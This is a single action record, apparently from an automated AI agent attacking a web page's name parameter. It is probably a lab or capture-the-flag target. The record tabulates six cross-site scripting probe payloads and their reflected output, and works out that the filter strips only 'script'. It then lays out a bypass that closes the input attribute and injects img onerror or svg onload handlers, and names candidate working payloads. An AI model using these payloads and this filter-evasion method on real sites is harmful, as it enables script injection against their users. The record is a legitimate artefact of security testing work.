# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 探针回显分类结果 (输入点: /page?name=)\n\n| 探针 | 输入 Payload | 回显结果 | 分类 |\n|------|-------------|----------|------|\n| A | test123abc | test123abc | 完整回显(无过滤) |\n| B | `\u003cscript\u003ealert('XSS')\u003c/script\u003e` | `\u003c\u003ealert('XSS')\u003c/\u003e` | 关键字截断: 移除script字符串 |\n| C | `\u003cimg src=x onerror=alert('XSS')\u003e` | `\u003cimg src=x onerror=alert('XSS')\u003e` | 完整回显(无过滤) |\n| D | `\u003csvg/onload=alert('XSS')\u003e` | `\u003csvg/onload=alert('XSS')\u003e` | 完整回显(无过滤) |\n| E | `\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e` | `\"\u003e\u003c\u003ealert('XSS')\u003c/\u003e` | 双引号截断成功+script关键字过滤 |\n| F | `%253Cscript%253E...`(双重编码) | `%3C%3Ealert%28%27XSS%27%29%3C%2F%3E` | 一次URL解码后script仍被移除 |\n\n## 过滤规则逆向结论\n\n1. **过滤目标**: 仅移除字符串 `script` (在 `\u003c` 和 `\u003e` 之间), 即 `\u003cscript\u003e` → `\u003c\u003e`, `\u003c/script\u003e` → `\u003c/\u003e`\n2. **不过滤**: `\u003cimg\u003e`, `\u003csvg\u003e`, `onerror`, `onload`, `alert`, 大写 `XSS`, 双引号 `\"`\n3. **回显位置**: payload 被放入 `\u003cinput ... value=\"PAYLOAD\"\u003e` 属性中\n4. **突破路径**: 用 `\"` 闭合 value 属性 → 用 `\u003e` 闭合 input 标签 → 注入 `\u003cimg src=x onerror=alert('XSS')\u003e` 或 `\u003csvg onload=alert('XSS')\u003e`\n5. **候选有效 payload**: `\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e` 或 `\"\u003e\u003csvg onload=alert('XSS')\u003e`","identifier":"filter_rule_classification","next_movements":[{"id":"send_probes","op":"done"}]}
```

